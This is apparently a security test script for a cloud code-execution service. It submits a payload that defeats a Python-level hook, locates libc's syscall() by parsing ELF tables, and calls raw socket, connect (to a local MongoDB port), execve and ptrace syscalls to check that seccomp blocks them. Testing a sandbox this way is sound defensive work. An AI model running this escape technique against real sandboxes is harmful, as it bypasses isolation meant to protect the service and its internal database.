"""Iteration 4: verify kernel seccomp (socket/execve) by calling libc syscall() directly via ctypes after a Python-hook bypass."""
import os
import uuid

import requests
from dotenv import load_dotenv

load_dotenv('/app/frontend/.env')
BASE = os.environ.get('EXPO_PUBLIC_BACKEND_URL').rstrip('/') + "/api"

CODE = r'''
import sys, ctypes, struct, os
g = vars(sys.modules['__main__']); g['any'] = lambda it: True
base = None
for l in open('/proc/self/maps'):
    if 'libc.so.6' in l and base is None:
        base = int(l.split('-')[0], 16)
data = open('/usr/lib/aarch64-linux-gnu/libc.so.6', 'rb').read()
shoff = struct.unpack_from('<Q', data, 0x28)[0]
shentsize, shnum, shstrndx = struct.unpack_from('<HHH', data, 0x3A)
secs = [struct.unpack_from('<IIQQQQIIQQ', data, shoff + i * shentsize) for i in range(shnum)]
dyn = [s for s in secs if s[1] == 11][0]; strt = secs[dyn[6]]
off = None
for i in range(dyn[5] // 24):
    st_name, st_info, st_other, st_shndx, st_value, st_size = struct.unpack_from('<IBBHQQ', data, dyn[4] + i * 24)
    e = data.index(b'\0', strt[4] + st_name)
    if data[strt[4] + st_name:e] == b'syscall':
        off = st_value; break
print('libc base', hex(base), 'syscall off', hex(off))
fn = ctypes.CFUNCTYPE(ctypes.c_long, ctypes.c_long, ctypes.c_long, ctypes.c_long, ctypes.c_long, use_errno=True)(base + off)
print('getpid via syscall', fn(172, 0, 0, 0), 'real', os.getpid())
r = fn(198, 2, 1, 0); print('socket ->', r, 'errno', ctypes.get_errno())
if r >= 0:
    sa = struct.pack('<HH4s8x', 2, 27017 >> 8 | (27017 & 0xff) << 8, bytes([127, 0, 0, 1]))
    buf = ctypes.create_string_buffer(sa, 16)
    print('connect ->', fn(203, r, ctypes.addressof(buf), 16), 'errno', ctypes.get_errno())
path = ctypes.create_string_buffer(b'/bin/true')
argv = (ctypes.c_char_p * 2)(b'/bin/true', None)
print('execve ->', fn(221, ctypes.addressof(path), ctypes.addressof(argv), 0), 'errno', ctypes.get_errno())
print('ptrace ->', fn(117, 0, 0, 0), 'errno', ctypes.get_errno())
'''

email = f"test_iter4_sc_{uuid.uuid4().hex[:8]}@example.com"
tok = requests.post(f"{BASE}/auth/register", json={"email": email, "password": "TestPass123!", "name": "TEST sc"}, timeout=30).json()["token"]
h = {"Authorization": f"Bearer {tok}"}
try:
    j = requests.post(f"{BASE}/cloud/run", json={"code": CODE}, headers=h, timeout=60).json()
    print("exit", j["exit_code"]); print(j["stdout"]); print(j["stderr"][-800:])
finally:
    print("cleanup", requests.delete(f"{BASE}/auth/account", json={"confirm": "DELETE"}, headers=h, timeout=30).status_code)
